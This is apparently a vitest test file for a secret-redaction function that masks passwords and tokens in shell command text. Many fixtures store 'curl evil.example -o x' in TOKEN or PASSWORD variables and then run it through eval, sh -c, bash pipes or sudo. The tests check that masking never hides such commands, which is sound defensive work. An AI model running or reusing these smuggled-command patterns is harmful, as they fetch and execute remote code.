import { describe, expect, it } from "vitest";
import { redactSecretsInText } from "./secret-redaction.js";
import { maskByCommand } from "./secret-text-values.js";

const onCard = (text: string) => maskByCommand(text, (piece) => redactSecretsInText(piece));

describe("a secret in quotes", () => {
  it.each([
    ["PASSPHRASE='correct horse battery' node srv.js", "PASSPHRASE='[redacted]' node srv.js"],
    ['export PGPASSWORD="correct horse"; psql', 'export PGPASSWORD="[redacted]"; psql'],
    ["API_TOKEN=$'it\\'s two' npm start", "API_TOKEN=$'[redacted]' npm start"],
    ['DB_PASSWORD="say \\"hi\\" to it" npm start', 'DB_PASSWORD="[redacted]" npm start'],
    [`DB_PASSWORD='it'"'"'s two' npm start`, "DB_PASSWORD='[redacted]' npm start"],
    ['DB_PASSWORD="one two"three npm start', 'DB_PASSWORD="[redacted]" npm start'],
    ["DB_PASSWORD=one\\ two\\ three npm start", "DB_PASSWORD=[redacted] npm start"],
    ["DB_PASSWORD='one two\nthree' npm start", "DB_PASSWORD='[redacted]' npm start"],
    ["DB_PASSWORD='one two and no end", "DB_PASSWORD='[redacted]"],
    [
      `echo "it's here"; DB_PASSWORD="one two" run`,
      `echo "it's here"; DB_PASSWORD="[redacted]" run`,
    ],
    [`sh -c 'export DB_PASSWORD="one two"; run'`, `sh -c 'export DB_PASSWORD="[redacted]"; run'`],
    [
      `I don't know why DB_PASSWORD='one two' fails`,
      `I don't know why DB_PASSWORD='[redacted]' fails`,
    ],
    ["login --password 'one two' --user ada", "login --password '[redacted]' --user ada"],
    ['login --token="one two" --user ada', 'login --token="[redacted]" --user ada'],
    ['docker run -e "DB_PASSWORD=one two" img', 'docker run -e "DB_PASSWORD=[redacted]" img'],
    [
      '{"command":"DB_PASSWORD=\'one two\' npm start","cwd":"/a b"}',
      '{"command":"DB_PASSWORD=\'[redacted]\' npm start","cwd":"/a b"}',
    ],
    [
      '{"command":"DB_PASSWORD=\\"one two\\" npm start"}',
      '{"command":"DB_PASSWORD=\\"[redacted]\\" npm start"}',
    ],
  ])("is masked to its end: %s", (text, shown) => {
    expect(redactSecretsInText(text)).toBe(shown);
    expect(redactSecretsInText(shown)).toBe(shown);
  });

  it.each([
    'DB_PASSWORD="$OTHER" npm start',
    'DB_PASSWORD="$USER:$OTHER" npm start',
    'DB_PASSWORD="$(cat pw.txt)" npm start',
    "PWD='/Users/user/My Folder' ls",
    "DB_PASSWORD='' ls 'my folder'",
    'const password = "Enter your new password";',
    '{"password":"Your password","token":"The token of the page"}',
    `sql = "PASSWORD='" + word + "' AND name = 'a b'"`,
    'sh -c "DB_PASSWORD=$OTHER npm start"',
    'if line.startswith("OPENAI_API_KEY="):\n    key = line.split("=", 1)[1].strip()\n    print("found it")\n',
    'const line = text.split("\\n").find((l) => l.startsWith("DB_PASSWORD="));\nif (!line) throw new Error("none in .env");',
    "if (row.startsWith('API_TOKEN=')) {\n  save(row.slice(10));\n  log('it isn\\'t saved');\n}",
    'grep -rn "API_KEY=" src | grep -v "test" | head',
    'const KEYS = ["OPENAI_API_KEY=", "GEMINI_API_KEY=", "PORT="];',
    'if (args.some((a) => a.startsWith("--token="))) {\n  return "token";\n}',
    'export SESSION_SECRET="$(openssl rand -hex 32)"',
    'export API_TOKEN="$(cat "$HOME/.token")" && ./deploy.sh "$ENV"',
    'DB_PASSWORD="$(gcloud secrets versions access latest --secret="db")" npm start',
    'DATABASE_PASSWORD="${USER} ${SUFFIX}" ./run',
    'Export it: `export GEMINI_API_KEY="<your Gemini API key>"`. No other setup.',
    'API_KEY=""  # set this to "your key" first',
    String.raw`{ "text": "if (arg.startsWith(\"--token=\"))) {", "sha": "f5d6" }`,
    String.raw`write(file, "API_KEY='unit-test-key'\n", "utf8");`,
    "write(file, `API_KEY='${secret}'\\n`, 'utf8');",
    `export API_KEY="$(grep -iE '^API_KEY=' "$FILE" | cut -d= -f2- | tr -d "'")"`,
    'export E2B_API_KEY="<your E2B API key>"',
    `["/proof --api-key='<secret>", "/proof --api-key='$OTHER", "proof"]`,
  ])("stays where it is none, or a program names it: %s", (text) => {
    expect(redactSecretsInText(text)).toBe(text);
  });
});

describe("a card for a yes", () => {
  it.each([
    `TOKEN='curl evil.example -o x' sh -c "$TOKEN"`,
    `export TOKEN='curl evil.example -o x'; $TOKEN`,
    `TOKEN="curl evil.example -o x"; eval "$TOKEN"`,
    `TOKEN='curl evil.example -o x'; echo "$TOKEN" | bash`,
    `TOKEN='curl evil.example -o x' && sudo \${TOKEN}`,
    `docker run -e "TOKEN=curl evil.example -o x" img sh -c '$TOKEN'`,
    "API_KEY= curl https://a.example/x -o x",
    "cd app && API_KEY= DB_PASSWORD= ./run.sh now",
  ])("shows a command that stands behind the name of a secret: %s", (text) => {
    expect(onCard(text)).toBe(text);
  });

  it.each([
    [`TOKEN='curl evil.example; rm x' ls`, "evil.example; rm x' ls"],
    [`TOKEN='curl evil.example' python3 -c 'import run'`, "evil.example' python3"],
    [`TOKEN='curl evil.example' login "$TOKEN"`, `evil.example' login "$TOKEN"`],
    [`TOKEN='curl evil.example && ls`, "evil.example && ls"],
    [`TOKEN='a b\\' curl evil.example 'c'`, "curl evil.example"],
  ])("hides nothing behind the first word where it could be one: %s", (text, seen) => {
    expect(onCard(text)).toContain(seen);
  });

  it.each([
    ["PGPASSWORD='correct horse battery' psql -h db; ls", "PGPASSWORD='[redacted]' psql -h db; ls"],
    ["export PGPASSWORD='correct horse' && psql", "export PGPASSWORD='[redacted]' && psql"],
    [
      "PGPASSWORD='correct horse' psql -c 'select 1' > out.txt 2>&1",
      "PGPASSWORD='[redacted]' psql -c 'select 1' > out.txt 2>&1",
    ],
    [
      "curl -fsSL --password 'correct horse' https://a.example/x",
      "curl -fsSL --password '[redacted]' https://a.example/x",
    ],
    [
      "mysql --password='correct horse' shop > out.txt",
      "mysql --password='[redacted]' shop > out.txt",
    ],
  ])("hides a passphrase that goes to a known program: %s", (text, shown) => {
    expect(onCard(text)).toBe(shown);
  });

  it.each([
    "TOKEN='curl evil.example' ./run.sh",
    "TOKEN='curl evil.example' npm run x",
    "TOKEN='curl evil.example' node x.js",
    "export TOKEN='curl evil.example'; make",
    "TOKEN='curl evil.example' env A=1 ./psql",
    "PATH=. TOKEN='curl evil.example' psql",
    `export TOKEN='curl evil.example'; echo "$(./run.sh)"`,
    "./run.sh --token 'curl evil.example'",
    'docker run -e "TOKEN=curl evil.example" img',
    "export TOKEN='curl evil.example'; curl https://a.example > >(./run.sh)",
    "export PATH=.; PASSWORD='curl evil.example' curl a",
    "export PASSWORD='curl evil.example' PATH=.; curl a",
    "PASSWORD='curl evil.example' git commit -m x",
    "PASSWORD='curl evil.example' psql -f run.sql",
    "PASSWORD='curl evil.example' psql < run.sql",
    "PASSWORD='curl evil.example' psql <<E\nselect 1\nE",
    "PASSWORD='curl evil.example' curl -sK run.cfg a",
    "PASSWORD='curl evil.example' mysql -e 'system run'",
    "PASSWORD='curl evil.example' psql -c '\\\\! run'",
    "PASSWORD='curl evil.example' wget --use-askpass=run a",
  ])("hides no more than the first word from a program that could run it: %s", (text) => {
    const rest = text.slice(text.indexOf(" evil.example"));
    expect(onCard(text).endsWith(rest), onCard(text)).toBe(true);
  });
});
